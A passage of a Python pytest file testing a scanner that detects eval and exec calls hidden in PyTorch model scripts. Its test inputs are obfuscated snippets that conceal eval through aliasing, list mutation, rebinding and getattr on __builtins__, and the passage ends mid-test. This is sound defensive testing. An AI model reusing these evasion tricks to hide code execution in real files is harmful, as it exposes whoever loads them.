    def test_mapping_subscript_writes_select_receiver_before_key(self, write: str) -> None:
        _assert_writer_callbacks(
            "d = {'run': len}; q = [d.copy()]; other = OTHER\n"
            "def key(): q[0] = {'run': VALUE}; return 'run'\n"
            f"{write}; q[0]['run'](payload)"
        )

    def test_unresolved_key_invalidates_flat_mapping_copy_only(self) -> None:
        prefix = "d = {'run': eval}; q = d.copy(); k = ''.join(['r', 'un']); q[k] = len"
        for name in ("d", "q"):
            program = f"{prefix}; {name}['run'](payload)"
            assert _analyze_aliases(program) == ({"eval"} if name == "d" else set(), {"jit_sequence_work_limit"})

    def test_known_update_after_unknown_source_tracks_final_child(self) -> None:
        source = "p = [eval, len]; q = {'run': [len]}; q.update(unknown, run=p); p.reverse()"
        _assert_reversed_pair(source, "q['run']", limits={"jit_sequence_work_limit"})

    @pytest.mark.parametrize("write", ["q[k] = p", "q.__setitem__(k, p)"])
    def test_projection_after_unresolved_mapping_write_reports_incomplete(self, write: str) -> None:
        program = f"p = [eval, len]; q = {{'x': p}}; {write}; q['x'].reverse(); q['x'][0]('0')"
        assert _analyze_aliases(program) == (set(), {"jit_sequence_work_limit"})

    @pytest.mark.parametrize(
        ("derive", "remove"),
        [
            ("r + []", "r.pop(0)"),
            ("[None] + r + []", "r.pop(0); r.pop(-2)"),
            ("r * 2", "r.pop(0)"),
            ("[*r] + []", "r.pop(0)"),
            ("r[::-1]", "r.pop()"),
        ],
    )
    def test_sequence_reshapes_keep_live_child_positions(self, derive: str, remove: str) -> None:
        for index in (0, 1):
            source = f"r = [[eval, len], [len, eval]]; q = r[-1]; q.reverse(); r = {derive}; {remove}"
            assert _analyze_aliases(f"{source}; r[0][{index}](payload)") == ({"eval"} if index == 0 else set(), set())

    @pytest.mark.parametrize(
        "setup",
        [
            "q = [eval] + [len]; q[0:1] = [len, eval]; q.pop(0)",
            "q = [len]; s = q; s[-1:-1] = (eval,)",
            "q = [len, eval, len]; del q[:1]",
            "r = [[len, len]]; q = r[0]; r[0][:1] = [eval]",
            "p = [len, eval]; r = [None, None]; r[1:0] = [p]; p.reverse(); del r[:1]; q = r[0]",
        ],
    )
    def test_slice_writes_preserve_list_aliases_and_offsets(self, setup: str) -> None:
        for index in (0, 1):
            assert _analyze_aliases(f"{setup}; q[{index}](payload)") == ({"eval"} if index == 0 else set(), set())

    @pytest.mark.parametrize("write", ["q[:n] = [len]", "q[::2] = [len]", "del q[::-1]", "r[i][:] = [len]"])
    def test_unresolved_list_slice_mutations_report_incomplete(self, write: str) -> None:
        assert _analyze_aliases(f"q = [eval, len]; r = [q]; {write}") == (set(), {"jit_sequence_work_limit"})

    @pytest.mark.parametrize(
        "source",
        [
            "q = [eval, eval, len]; q.remove(eval)",
            "q = [eval, eval, len]; list.remove(q, eval)",
            "p = [len]; r = [p, [eval, len]]; r.remove(p); q = r[0]",
            "q = [len, eval, len]; list.__delitem__(q, 0)",
            "q = [len, eval]; list.reverse(q)",
        ],
    )
    def test_known_list_writes_preserve_first_match_and_offsets(self, source: str) -> None:
        for index in (0, 1):
            assert _analyze_aliases(f"{source}; q[{index}](payload)") == ({"eval"} if index == 0 else set(), set())

    @pytest.mark.parametrize(
        "write",
        [
            "q.remove(len)",
            "q.remove(eval)",
            "list.remove(q, item)",
            "q.sort(key=key)",
            "q.pop(i)",
            "list.insert(q, i, len)",
            "q.extend(values)",
            "q.__setitem__(*args)",
            "q.__delitem__(slice(1))",
            "q.__iadd__(values)",
            "q.__imul__(n)",
        ],
    )
    def test_unresolved_list_write_reports_incomplete(self, write: str) -> None:
        # A slot with no tracked callback could match before the known eval slot.
        source = f"q = [eval, len]; q[0:1] = [len, eval]; {write}; q[0](payload)"
        assert _analyze_aliases(source)[1] == {"jit_sequence_work_limit"}

    @pytest.mark.parametrize(
        "write",
        [
            "r = q.insert; r(0, len)",
            "r = list.insert; r(q, 0, len)",
            "getattr(q, 'insert')(0, len)",
            "r = type(q).insert; r(q, 0, len)",
            "cls = q.__class__; r = getattr(cls, 'insert'); r(q, 0, len)",
            "cls = getattr(q, '__class__'); r = cls.insert; r(q, 0, len)",
        ],
    )
    def test_escaped_list_write_cannot_silently_hide_a_callback(self, write: str) -> None:
        source = f"q = [len, eval, len]; q = q + [len]; {write}; q[:1] = []; q[1](payload)"
        assert _analyze_aliases(source)[1] == {"jit_sequence_work_limit"}

    def test_direct_list_write_and_read_only_reference_stay_precise(self) -> None:
        source = "q = [len, eval]; r = q.copy; q.insert(0, len); q[:1] = []; q[1](payload)"
        assert _analyze_aliases(source) == ({"eval"}, set())

    def test_list_class_alias_keeps_direct_calls_precise(self) -> None:
        prefix = "q = [len, eval]; other = type({}).clear; cls = type(q); cls.insert(q, 0, len); q[:1] = []"
        for index in (0, 1):
            assert _analyze_aliases(f"{prefix}; q[{index}](payload)") == ({"eval"} if index else set(), set())

    def test_nested_dynamic_constructors_do_not_repeat_type_analysis(self) -> None:
        class CountingVisitor(_DangerousBuiltinCallVisitor):
            reads = 0

            def _resolve_builtin_helper(self, node: ast.AST) -> str | None:
                self.reads += 1
                assert self.reads < 256
                return super()._resolve_builtin_helper(node)

        expression = "type(" * 8 + "q" + ")([])" * 8
        visitor = CountingVisitor({"eval"}, limits=set())
        visitor.visit(ast.parse(f"q = (); cls = {expression}; eval(payload)"))
        assert visitor.findings == {"eval"}

    def test_many_list_class_aliases_share_the_lookup_budget(self) -> None:
        limits: set[str] = set()
        visitor = _DangerousBuiltinCallVisitor({"eval"}, limits=limits)
        visitor.work.index_entries = 64
        source = "q = []\n" + "".join(f"alias{i} = type(q)\n" for i in range(32))
        visitor.visit(ast.parse(source + "eval(payload)"))
        assert len(visitor.state[0].modules) <= 11
        assert limits == {"jit_sequence_work_limit"}
        assert visitor.findings == {"eval"}

    def test_unknown_removal_does_not_attribute_a_stale_callback(self) -> None:
        source = "q = [len, eval, len]; q.remove(len); q[1](payload)"
        assert _analyze_aliases(source) == (set(), {"jit_sequence_work_limit"})
        # Keep prior evidence and the new length for subsequent writes.
        source = "exec(data); " + source + "; q.append(eval); q[2](payload)"
        assert JITScriptDetector._dangerous_builtin_calls_in_tree(ast.parse(source)) == {"exec", "eval"}

    def test_popped_list_keeps_its_live_identity(self) -> None:
        for index in (0, 1):
            source = f"p = [len, eval]; r = [p] + []; p.reverse(); q = r.pop(); q.reverse(); p[{index}](v)"
            assert _analyze_aliases(source) == ({"eval"} if index else set(), set())

    def test_repeated_nested_parent_writes_bound_snapshot_names(self) -> None:
        visitor = _DangerousBuiltinCallVisitor({"eval"}, limits=set())
        visitor.visit(ast.parse("r = [[len]]; r.reverse()\n" * 256))
        assert visitor.limits == {"jit_sequence_work_limit"}
        assert len(visitor.state[0].identities) <= 129

    def test_sequence_write_without_identity_keeps_local_slots_and_warns(self) -> None:
        setup = "def make():\n    if flag: return [eval, len]\n    return [len, len]\nq = make()"
        assert _analyze_aliases(f"{setup}\nq.reverse(); q[-1]('0')") == ({"eval"}, {"jit_sequence_work_limit"})

    @pytest.mark.parametrize(
        "choice",
        [
            "q if flag else (q.reverse(), [len])[1]",
            "(q.reverse(), [len])[1] if flag else q",
            "[q if flag else (q.reverse(), [len])[1]][0]",
            "q if flag else change(q)",
        ],
    )
    def test_mutating_conditional_arm_does_not_change_the_other_arm(self, choice: str) -> None:
        for entries in ("len, eval", "eval, len"):
            source = f"def change(items): items.reverse(); return [len]\nq = [{entries}]; p = {choice}"
            assert _analyze_aliases(f"{source}; p.reverse(); p[0]('0')") == (
                {"eval"} if entries == "len, eval" else set(),
                set(),
            )

    def test_early_sequence_choice_still_reports_unknown_length(self) -> None:
        source = "q = [len, eval]; p = q.copy() if flag else list(items); p.reverse(); p[0]('0')"
        assert _analyze_aliases(source) == ({"eval"}, {"jit_sequence_work_limit"})

    def test_equal_length_choices_share_one_alternate_pass(self, monkeypatch: pytest.MonkeyPatch) -> None:
        visitor = _DangerousBuiltinCallVisitor({"eval"}, limits=set())
        original = _DangerousBuiltinCallVisitor.visit_Module
        passes = 0

        def counted(self: _DangerousBuiltinCallVisitor, tree: ast.Module) -> None:
            nonlocal passes
            passes += 1
            assert passes <= 2 and self.work is visitor.work
            original(self, tree)

        monkeypatch.setattr(_DangerousBuiltinCallVisitor, "visit_Module", counted)
        choices = "".join(f"q = [len] if flag{i} else [len]\n" for i in range(12))
        visitor.visit(ast.parse(choices + "q.append(eval); q[-1]('0')"))
        assert passes == 2
        assert visitor.findings == {"eval"}
        assert visitor.limits == {"jit_sequence_work_limit"}

    @pytest.mark.parametrize(
        "choice",
        [
            "p = scalar if flag else q",
            "p = q if flag else scalar",
            "if flag: p = scalar\nelse: p = q",
            "if flag: p = q\nelse: p = scalar",
        ],
    )
    def test_mixed_sequence_choice_follows_later_alias_writes(self, choice: str) -> None:
        for i in (0, 1):
            source = f"scalar = None; q = [len, eval]; del q[0:1]\n{choice}\nq.insert(-1, len); p[{i}](payload)"
            assert _analyze_aliases(source) == ({"eval"} if i else set(), set())

    @pytest.mark.parametrize(
        "select",
        ["[] or p", "True and p", "p or p.reverse()", "empty or p", "flag and p", "flag or p"],
    )
    def test_boolean_choice_keeps_the_selected_list_identity(self, select: str) -> None:
        for callback in ("eval", "len"):
            source = f"empty = []; p = [{callback}, len]; q = {select}; q.insert(0, len); del p[:1]; p[0](payload)"
            assert _analyze_aliases(source) == ({"eval"} if callback == "eval" else set(), set())

    def test_multiple_boolean_choices_report_incomplete(self) -> None:
        source = "p = [len]; q = first and second and p; q.append(eval); p[-1](payload)"
        assert _analyze_aliases(source) == ({"eval"}, {"jit_sequence_work_limit"})

    def test_mixed_choice_with_unknown_sequence_length_reports_incomplete(self) -> None:
        source = "q = list(items); p = None if flag else q; q.append(eval); p[-1](payload)"
        assert _analyze_aliases(source) == ({"eval"}, {"jit_sequence_work_limit"})

    @pytest.mark.parametrize(
        "source", ["p = [len] if a else None", "if b: q = []\nelse: q = 0", "p = len if a else None; q = 1 if b else 0"]
    )
    def test_scalar_choice_does_not_report_unknown_sequence_length(self, source: str) -> None:
        assert _analyze_aliases(source)[1] == set()

    @pytest.mark.parametrize(
        "source",
        [
            "p = [len] if a else None\nif b: q = []\nelse: q = 0",
            "p = [] if a else [len]\nq = [len] if b else []\nr = p + q + [eval]\nr[0]('0')",
            "def f(flag): return list(values) if flag else [len]\np = f(a)\nq = f(b)",
            "def f(flag): return [] if flag else [len]\np = f(a)\nq = f(b)\nr = p + q + [eval]\nr[1]('0')",
        ],
    )
    def test_independent_sequence_choices_report_unexplored_combinations(self, source: str) -> None:
        assert _analyze_aliases(source)[1] == {"jit_sequence_work_limit"}

    @pytest.mark.parametrize(
        "empty",
        ["[]", "list()", "[len][:0]", "[len] * 0", "[] + []", "[len]; q.clear()", "[len]; q.pop()"],
    )
    @pytest.mark.parametrize("join", ["q + [len]", "(q + list([len])) * 1"])
    def test_empty_sequence_alias_preserves_concatenation_offsets(self, empty: str, join: str) -> None:
        prefix = f"q = {empty}\n    q = {join}\n    q.append(eval)\n    "
        _assert_benign_body_no_builtin(prefix + "return q[0](value)")
        _assert_eval_body_detected(prefix + "return q[1](value)")

    @pytest.mark.parametrize("write", ["q.append(eval)", "q += [eval]"])
    @pytest.mark.parametrize("prefix_expr", ["list(value) + [len]", "(list(value) + [len]) * 1"])
    def test_unknown_sequence_prefix_does_not_place_later_callback_at_zero(self, write: str, prefix_expr: str) -> None:
        prefix = f"q = {prefix_expr}\n    "
        _assert_benign_body_no_builtin(prefix + write + "\n    return q[0](value)")

    def test_materialized_reversal_preserves_empty_and_nonempty_branches(self) -> None:
        prefix = "q = list(reversed([])) if value else [len]\n    q = q + [eval]\n    q.reverse()\n    "
        _assert_eval_body_detected(prefix + "return q[-1](value)")
        prefix = "p = [eval, len]\n    q = list(reversed(p)) * 2\n    q.append(eval)\n    "
        _assert_benign_body_no_builtin(prefix + "return q[0](value)")
        _assert_eval_body_detected(prefix + "return q[-1](value)")
        prefix = "p = [len, len]\n    q = tuple(reversed([eval, *p]))\n    "
        _assert_benign_body_no_builtin(prefix + "return q[1](value)")
        _assert_eval_body_detected(prefix + "return q[2](value)")

    @pytest.mark.parametrize(
        ("materialize", "position"),
        [("list(reversed(p))", -1), ("tuple(reversed(p))", 1), ("list(p)", 0), ("tuple(p)", -2)],
    )
    def test_materialized_sequence_shares_children_at_their_new_positions(
        self, materialize: str, position: int
    ) -> None:
        prefix = f"p = [[eval, len], [len, len]]\n    q = {materialize}\n    q[{position}].reverse()\n    "
        _assert_benign_body_no_builtin(prefix + f"return q[{position}][0](value)")
        _assert_eval_body_detected(prefix + "return p[0][1](value)")

    def test_starred_list_write_keeps_expanded_child_positions(self) -> None:
        prefix = "p = [[len, len], [len, len]]; q = [*p]; q[0] = [len, eval]; q[0].reverse(); "
        for index in (-1, -2):
            assert _analyze_aliases(f"{prefix}q[{index}][0]('0')") == ({"eval"} if index == -2 else set(), set())

    def test_unknown_starred_list_does_not_invent_a_last_position(self) -> None:
        limits: set[str] = set()
        tree = ast.parse("q = [*unknown]; q[0] = [len, eval]; q[0].reverse(); q[-1][0]('0')")
        assert not JITScriptDetector._dangerous_builtin_calls_in_tree(tree, limits=limits)
        assert "jit_sequence_work_limit" in limits

    def test_starred_prefix_in_concatenation_keeps_its_length(self) -> None:
        prefix = "p = [len, len]\n    q = [len, *p] + [len]\n    q.append(eval)\n    "
        _assert_benign_body_no_builtin(prefix + "return q[3](value)")
        _assert_eval_body_detected(prefix + "return q[4](value)")

    @pytest.mark.parametrize(
        "body",
        [
            "q.append(eval)",
            "q.insert(-1, eval)",
            "q.reverse(); q.append(eval)",
            "q.extend([eval])",
            "q += [eval]",
            "p = []; p.extend(q); q = p; q.append(eval)",
            "_, *q = q; q.append(eval)",
            "def run(cb, *rest): cb('0')\nrun(*q, eval)",
        ],
    )
    def test_unindexed_sequences_do_not_shift_later_callbacks(self, body: str) -> None:
        # Insufficient to index 17 slots, but enough to index a later small write.
        visitor = _DangerousBuiltinCallVisitor({"eval", "exec"}, limits=set())
        visitor.work.index_entries = 4
        source = f"q = [{'len,' * 17}]\n{body}\nq[0]('0')\nexec('0')"
        visitor.visit(ast.parse(source))
        assert visitor.limits == {"jit_sequence_work_limit"}
        assert visitor.findings == {"exec"}

    def test_clear_reestablishes_an_empty_sequence_after_a_declined_read(self) -> None:
        visitor = _DangerousBuiltinCallVisitor({"eval"}, limits=set())
        visitor.work.index_entries = 0
        source = f"q = [{'len,' * 17}]\nq.reverse()\nq.clear()\nq.append(eval)\nq[0]('0')"
        visitor.visit(ast.parse(source))
        assert visitor.limits == {"jit_sequence_work_limit"}
        assert visitor.findings == {"eval"}

    def test_unreadable_slots_preserve_a_known_length_across_reversal(self) -> None:
        for index in (0, -1):
            visitor = _DangerousBuiltinCallVisitor({"eval"}, limits=set())
            visitor.work.index_entries = 0
            # Small snapshots still establish the length without a cached index.
            visitor.visit(ast.parse(f"q = [len, len]\nq.reverse()\nq.append(eval)\nq[{index}]('0')"))
            assert visitor.limits == {"jit_sequence_work_limit"}
            assert visitor.findings == ({"eval"} if index == -1 else set())

    @pytest.mark.parametrize(("index", "dangerous"), [(0, False), (3, True), (-1, True)])
    def test_attribute_keeps_sequence_length_before_first_tracked_slot(self, index: int, dangerous: bool) -> None:
        source = f"class C: pass\nc=C(); c.q=list(range(3)); c.q[0]=len; c.q.append(eval); c.q[{index}]('0')"
        assert _analyze_aliases(source) == ({"eval"} if dangerous else set(), set())

    @pytest.mark.parametrize("size", [0, 3, 1_000_000])
    @pytest.mark.parametrize("nested", ["q = [items]", "q = {0: items}", "q = [None]; q[0] = items"])
    def test_nested_sequence_keeps_shape_before_first_tracked_slot(self, size: int, nested: str) -> None:
        prefix = f"items = list(range({size})); {nested}; "
        if size:
            prefix += "q[0][0] = len; "
        prefix += "q[0].append(eval); "
        for index in (0, size, -1):
            assert _analyze_aliases(f"{prefix}q[0][{index}]('0')") == (
                {"eval"} if index in (size, -1) else set(),
                set(),
            )

    def test_append_to_list_constructor_preserves_known_tail(self) -> None:
        _assert_eval_body_detected("q = list(range(0))\n    q.append(eval)\n    return q[-1](value)")
        _assert_benign_body_no_builtin("q = list(range(0))\n    q.append(len)\n    return q[-1](value)")

    def test_sparse_concatenation_tracks_callbacks_through_reverse(self) -> None:
        prefix = "callbacks = ([len] * 4096 + ([eval] + [len]))[::-1]\n    "
        _assert_eval_body_detected(prefix + "return callbacks[1](value)")
        _assert_benign_body_no_builtin(prefix + "return callbacks[0](value)")

    def test_conditional_callback_write_and_definite_replacement(self) -> None:
        prefix = "callbacks = [len]\n    if flag:\n        callbacks[0] = eval\n    "
        _assert_eval_body_detected(prefix + "return callbacks[0](value)")
        _assert_benign_body_no_builtin(prefix + "callbacks[0] = len\n    return callbacks[0](value)")

    @pytest.mark.parametrize(
        "expression",
        [
            "list([(p.reverse(),len)[1]]) + [] + []",
            "list([(p.reverse(),len)[1]])[1:][:] + [] + []",
            "([(p.reverse(),len)[1]] + [])[0:0][::1] + [] + []",
            "([(p.reverse(),len)[1]] + [] + [])[1:1]" + " + []" * 6,
            "list([(p.reverse(),len)[1]]) * 1 + []",
            "[] + list([(p.reverse(),len)[1]]) + []",
            "list([(p.reverse(),len)[1]])" + " + []" * 16,
            "list([(p.reverse(),len)[1]])" + " + []" * 64,
            "dict([('x', list([(p.reverse(), len)[1]]))])['x'] + [] + [] + [] + []",
            "[(p.reverse(),len)[1]] * 0 + [] + [] + []",
            "dict([('x',list([(p.reverse(),len)[1]]) + [] + [])])",
        ],
    )
    def test_sequence_binding_preserves_operand_order(self, expression: str) -> None:
        setup = f"p = [len, eval]\n    x = {expression}\n    "
        _assert_eval_body_detected(setup + "return p[0](value)")
        _assert_benign_body_no_builtin(setup + "return p[1](value)")

    @pytest.mark.parametrize(
        ("expr", "dangerous"),
        [
            ("list(p) + [p.reverse()]", 1),
            ("p * 2 + [p.reverse()]", 1),
            ("(p + []) + [p.reverse()]", 1),
            ("p + ([] + [p.reverse()])", 2),
            ("p + [(p := [])]", 1),
        ],
    )
    def test_arithmetic_freezes_slots_when_the_copy_occurs(self, expr: str, dangerous: int) -> None:
        for index in (1, 2):
            source = f"p = [eval, len]; q = {expr}; q.insert(0, len); q[{index}](payload)"
            assert _analyze_aliases(source) == ({"eval"} if index == dangerous else set(), set())

    @pytest.mark.parametrize("source", ["range(3)", "range(9, 3, -2)", "'abc'", "range(1000000000)"])
    def test_comprehension_splice_preserves_real_offsets(self, source: str) -> None:
        setup = f"q = [len for _ in {source}]\n    q[2:] = [eval]\n    "
        _assert_eval_body_detected(setup + "return q[2](value)")
        _assert_benign_body_no_builtin(setup + "return q[1](value)")

    @pytest.mark.parametrize(
        "source", ["[len for _ in values]", "[len for _ in range(3) if flag]", "[[len for _ in values]][0]"]
    )
    def test_sampled_comprehension_does_not_supply_splice_bounds(self, source: str) -> None:
        limits: set[str] = set()
        visitor = _DangerousBuiltinCallVisitor({"eval"}, limits=limits)
        visitor.visit(ast.parse(f"q = {source}; q[2:] = [eval]; q[1](value)"))
        assert not visitor.findings
        assert limits == {"jit_sequence_work_limit"}

    def test_comprehension_target_and_method_rotate_the_same_list(self) -> None:
        setup = (
            "p = [len, eval, len]\n    "
            "x = [([len for p[0], p[1], p[2] in [(p[1], p[2], p[0])]], len)[1]] + [] + []\n    "
            "y = list([(p.append(p.pop(0)), len)[1]]) + [] + []\n    "
        )
        _assert_eval_body_detected(setup + "return p[2](value)")
        _assert_benign_body_no_builtin(setup + "return p[1](value)")

    def test_grouping_accounts_for_calls_with_indexed_defaults(self) -> None:
        setup = (
            "p = []\n    def h(k=(p.reverse(),len)[1]): return k\n    "
            "p = [len, eval]\n    x = h([]) + [] + []\n    y = list([(p.reverse(),len)[1]]) + [] + []\n    "
        )
        _assert_eval_body_detected(setup + "return p[0](value)")
        _assert_benign_body_no_builtin(setup + "return p[1](value)")

    def test_rebound_function_default_preserves_earlier_findings(self) -> None:
        source = (
            "def f(v):\n    p=[len,eval]\n    x=list([(p.reverse(),len)[1]])+[]+[]\n    return p[0](v)\n"
            "def h(k=3): return k\ndef h(k=h()): return k\npad=h()\n"
        )
        detector = JITScriptDetector()
        assert any(f.builtin == "eval" for f in detector.scan_model(source.encode(), "pytorch", "payload.bin"))
        control = detector.scan_model(source.replace("p[0]", "p[1]").encode(), "pytorch", "payload.bin")
        assert not any(f.builtin == "eval" for f in control)
        assert not any(f.type == "analysis_incomplete" for f in control)

    def test_plain_forward_sum_keeps_complete_coverage(self) -> None:
        total = " + ".join(f"self.w{i}(x)" for i in range(32))
        source = f"def forward(self, x):\n    z = {total}\n    return z\n"
        findings = JITScriptDetector().scan_model(source.encode(), "pytorch", "payload.bin")
        assert not any(f.type == "analysis_incomplete" for f in findings)

    def test_inert_literal_does_not_force_flattening(self) -> None:
        padding = "def pad():\n    a = [(0,len)[1]][:0]" + " + []" * 18 + "\n"
        payload = "def f(v):\n    p = [len, eval]\n    x = list([(p.reverse(),len)[1]]) + [] + []\n    return p[0](v)\n"
        for source in (padding + payload, payload + padding):
            assert JITScriptDetector._dangerous_builtin_calls_in_tree(ast.parse(source)) == {"eval"}
            benign = source.replace("p[0]", "p[1]")
            assert not JITScriptDetector._dangerous_builtin_calls_in_tree(ast.parse(benign))

    @pytest.mark.parametrize("prefix", [b"", b"\x00\xff"])
    def test_sequence_work_limit_marks_analysis_incomplete(
        self, prefix: bytes, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        monkeypatch.setattr(_DangerousBuiltinCallVisitor, "_MAX_SEQUENCE_ENTRIES", 32)
        payload = b"def payload(v):\n    p=[len,eval]\n    x=list([(p.reverse(),len)[1]])+[]+[]\n    return p[0](v)\n"
        padding = b"q=[len]*16\nz=q+q+q\n"
        detector = JITScriptDetector()
        for source in (payload + padding, padding + payload):
            findings = detector.scan_model(prefix + source, "pytorch", "payload.bin")
            assert sum(f.details.get("reason") == "jit_sequence_work_limit" for f in findings) == 1
            assert any(f.builtin == "eval" and f.severity == "CRITICAL" for f in findings)
            control = detector.scan_model(prefix + source.replace(b"p[0]", b"p[1]"), "pytorch", "payload.bin")
            assert not any(f.builtin == "eval" for f in control)
            assert any(f.type == "analysis_incomplete" for f in control)
        simple = detector.scan_model(prefix + payload, "pytorch", "payload.bin")
        assert any(f.builtin == "eval" and f.severity == "CRITICAL" for f in simple)
        assert not any(f.type == "analysis_incomplete" for f in simple)

    def test_marker_free_code_keeps_incomplete_sequence_analysis(self, monkeypatch: pytest.MonkeyPatch) -> None:
        monkeypatch.setattr(_DangerousBuiltinCallVisitor, "_MAX_SEQUENCE_ENTRIES", 32)
        source = (
            b"pass;apply=lambda cb: cb(v);p=[len,apply];q=[len]*16;y=list([len])"
            + b"+q" * 10
            + b";x=list([(p.reverse(),len)[1]])+[]+[];p[0](eval)\n"
        )
        findings = JITScriptDetector().scan_model(source, "pytorch", "payload.bin")
        assert any(f.details.get("reason") == "jit_sequence_work_limit" for f in findings)

    @pytest.mark.parametrize("suffix", ["[:0][:0]", "[:0]", "*0", "[1:1]"])
    def test_sliced_sequence_visits_mutation_only_once(self, suffix: str) -> None:
        body = "p=[len,eval]\n    x=[(p.reverse(),len)[1]]" + suffix + "+[]" * 8
        detector = JITScriptDetector()
        for index in (0, 1):
            source = f"def f(v):\n    {body}\n    return p[{index}](v)\n"
            findings = detector.scan_model(source.encode(), "pytorch", "payload.bin")
            assert not any(f.type == "analysis_incomplete" for f in findings)
            assert any(f.builtin == "eval" and f.severity == "CRITICAL" for f in findings) == (index == 0)

    def test_expensive_unknown_lengths_do_not_replay_writes(self) -> None:
        first = "x = list([(p.reverse(), len)[1]]) + [] + []"
        second = "y = [(p.reverse(), len)[1]] * 0" + " + []" * 12
        for a, b in ((first, second), (second, first)):
            source = f"p = [eval, len]\n{a}\n{b}\np[0](value)"
            assert _analyze_aliases(source) == ({"eval"}, set())
            benign = source.replace("p[0]", "p[1]")
            assert not JITScriptDetector._dangerous_builtin_calls_in_tree(ast.parse(benign))

    @pytest.mark.parametrize("expression,index", [("[eval]+p+p", 0), ("p+p+[eval]", -1)])
    def test_repeated_aliased_operands_limit_reindexing(
        self, monkeypatch: pytest.MonkeyPatch, expression: str, index: int
    ) -> None:
        monkeypatch.setattr(_DangerousBuiltinCallVisitor, "_MAX_SEQUENCE_ENTRIES", 32)
        source = f"p = [len] * 16\nitems = {expression}\nitems[{index}](v)"
        assert _analyze_aliases(source) == ({"eval"}, {"jit_sequence_work_limit"})
        assert not JITScriptDetector._dangerous_builtin_calls_in_tree(
            ast.parse(source.replace(f"items[{index}]", "items[3]"))
        )

    @pytest.mark.parametrize(
        "body",
        [
            "p=[len,eval]\nx=(p.reverse(),p[0],p.reverse())[1]\nx(v)",
            "p=[eval,len]\n(p.pop(0),len)[0](v)",
            "p=[eval,len]\nx=p.pop(0)\nx(v)",
            "p=[eval,len]\np.append(p.pop(0))\np[1](v)",
            "p=[len,eval]\np[0],p[1]=p[1],p[0]\np[0](v)",
            "p=[(0,t)[1] for t in [len,eval]]\np[1](v)",
            "def h(x): return x\np=[len,eval]\nx=h((p.reverse(),[len])[1])+[]+[]\np[0](v)",
            "def h(x): return x\np=[len,eval]\nx=h(x=(p.reverse(),[len])[1])+[]+[]\np[0](v)",
        ],
    )
    def test_indexed_callbacks_follow_evaluation_order(self, body: str) -> None:
        assert JITScriptDetector._dangerous_builtin_calls_in_tree(ast.parse(body)) == {"eval"}
        control = body.replace("len", "safe").replace("eval", "len").replace("safe", "eval")
        assert not JITScriptDetector._dangerous_builtin_calls_in_tree(ast.parse(control))

    @pytest.mark.parametrize(
        "body",
        [
            "p[0], q = 1, [len, eval]\n    q.reverse()\n    return q[0](value)",
            "p[0], run = 1, map\n    return list(run(eval, value))",
            "p[0], name = 1, 'eval'\n    return getattr(__builtins__, name)(value)",
            "p[0], module = 1, __builtins__\n    return module.eval(value)",
            "p[0], (name, lookup) = 1, ('eval', getattr)\n    return lookup(__builtins__, name)(value)",
            "p[0], *q, run = 1, 2, eval\n    return run(value)",
            "p[0], q = eval, p\n    return q[0](value)",
            "p[0] = eval\n    p, q = [len], p\n    return q[0](value)",
            "p[0] = eval\n    p[0], x = a, b = len, p[0]\n    return b(value)",
            "q = r = [len, eval]\n    q.reverse()\n    return r[0](value)",
        ],
    )
    def test_mixed_unpacking_keeps_full_alias_bindings(self, body: str) -> None:
        setup = "p = [0]\n    "
        _assert_eval_body_detected(setup + body)
        _assert_benign_body_no_builtin(setup + body.replace("eval", "len"))

    @pytest.mark.parametrize(
        "body",
        [
            "q=dict(run=p, other=(p:=[b,a])); q['run'].reverse(); q['run'][0]('0')",
            "d={'run':a}; q=d.copy(); r={'run':b}; q.update(dict(r), pad=r.clear()); q['run']('0')",
            "q=[[*p], p.reverse()][0]; q[1]('0')",
            "q=[(*p,), p.reverse()][0]; q[1]('0')",
        ],
    )
    def test_captured_constructor_and_spread_entries_keep_the_selected_object(self, body: str) -> None:
        for a, b in (("len", "eval"), ("eval", "len")):
            assert _analyze_aliases(f"a={a}; b={b}; p=[a,b]; {body}") == ({"eval"} if b == "eval" else set(), set())

    @pytest.mark.parametrize(("target", "index"), [("first", 0), ("middle[-1]", 1), ("last", 2)])
    def test_starred_unpacking_preserves_child_aliases(self, target: str, index: int) -> None:
        setup = "p = [eval, len]; q = [p.copy(), p.copy(), p.copy()]; first, *middle, last = q; "
        for slot, callback in ((0, "len"), (1, "eval")):
            source = f"{setup}{target}[{slot}] = {callback}; q[{index}][{slot}]('0')"
            assert _analyze_aliases(source) == ({"eval"} if slot else set(), set())

    @pytest.mark.parametrize(
        "literal",
        [
            "[p, (p := [eval, len])]",
            "((x := p), (p := new))",
            "{0: p, 1: (p := new)}",
            "[box[0], (box := new)]",
            "[obj.child, (obj := new)]",
        ],
    )
    def test_literal_captures_child_before_later_rebinding(self, literal: str) -> None:
        prefix = "class C: pass\np = [len, eval]; new = [eval, len]; box = [p]; obj = C(); obj.child = p; "
        prefix += f"q = {literal}; q[0].reverse(); "
        for expression, dangerous in (("q[0][0]", True), ("q[0][1]", False), ("p[0]", True)):
            assert _analyze_aliases(f"{prefix}{expression}('0')") == ({"eval"} if dangerous else set(), set())

    @pytest.mark.parametrize(
        "write",
        [
            "q[0].insert(0, (q := replacement))",
            "list.insert(q[0], 0, (q := replacement))",
            "list.insert([] if False else q[0], 0, (q := replacement))",
            "q[0].__setitem__(0, (q := replacement))",
        ],
    )
    def test_mutation_selects_child_before_argument_rebinds_parent(self, write: str) -> None:
        for callback in ("len", "eval"):
            prefix = f"q = [[len]]; original = q[0]; replacement = [[{callback}, len]]; {write}; "
            for lookup in ("q[0][0]", "original[0][0][0]"):
                assert _analyze_aliases(f"{prefix}{lookup}('0')") == ({"eval"} if callback == "eval" else set(), set())

    @pytest.mark.parametrize(
        "write",
        [
            "q[0].update(run=swap())",
            "dict.update(q[0], {'run': swap()})",
            "(q[0] if True else d).update(run=swap())",
            "dict.update(d if False else (True and q[0]), run=swap())",
        ],
    )
    def test_mapping_update_selects_receiver_before_argument_replaces_it(self, write: str) -> None:
        for before, after in (("eval", "len"), ("len", "eval")):
            prefix = (
                f"d = {{'run': {before}}}; q = [d.copy()]; original = q[0]\n"
                f"def swap(): q[0] = {{'run': {before}}}; return {after}\n{write}\n"
            )
            for lookup, callback in (("q[0]", before), ("original", after)):
                assert _analyze_aliases(f"{prefix}{lookup}['run']('0')") == (
                    {"eval"} if callback == "eval" else set(),
                    set(),
                )

    def test_mapping_union_writes_back_the_original_receiver(self) -> None:
        for before, after in (("len", "eval"), ("eval", "len")):
            prefix = (
                f"d = {{'run': {before}}}; q = [d.copy()]; original = q[0]\n"
                f"def swap(): q[0] = {{'run': {after}}}; return {before}\n"
                "q[0] |= {'pad': swap()}\n"
            )
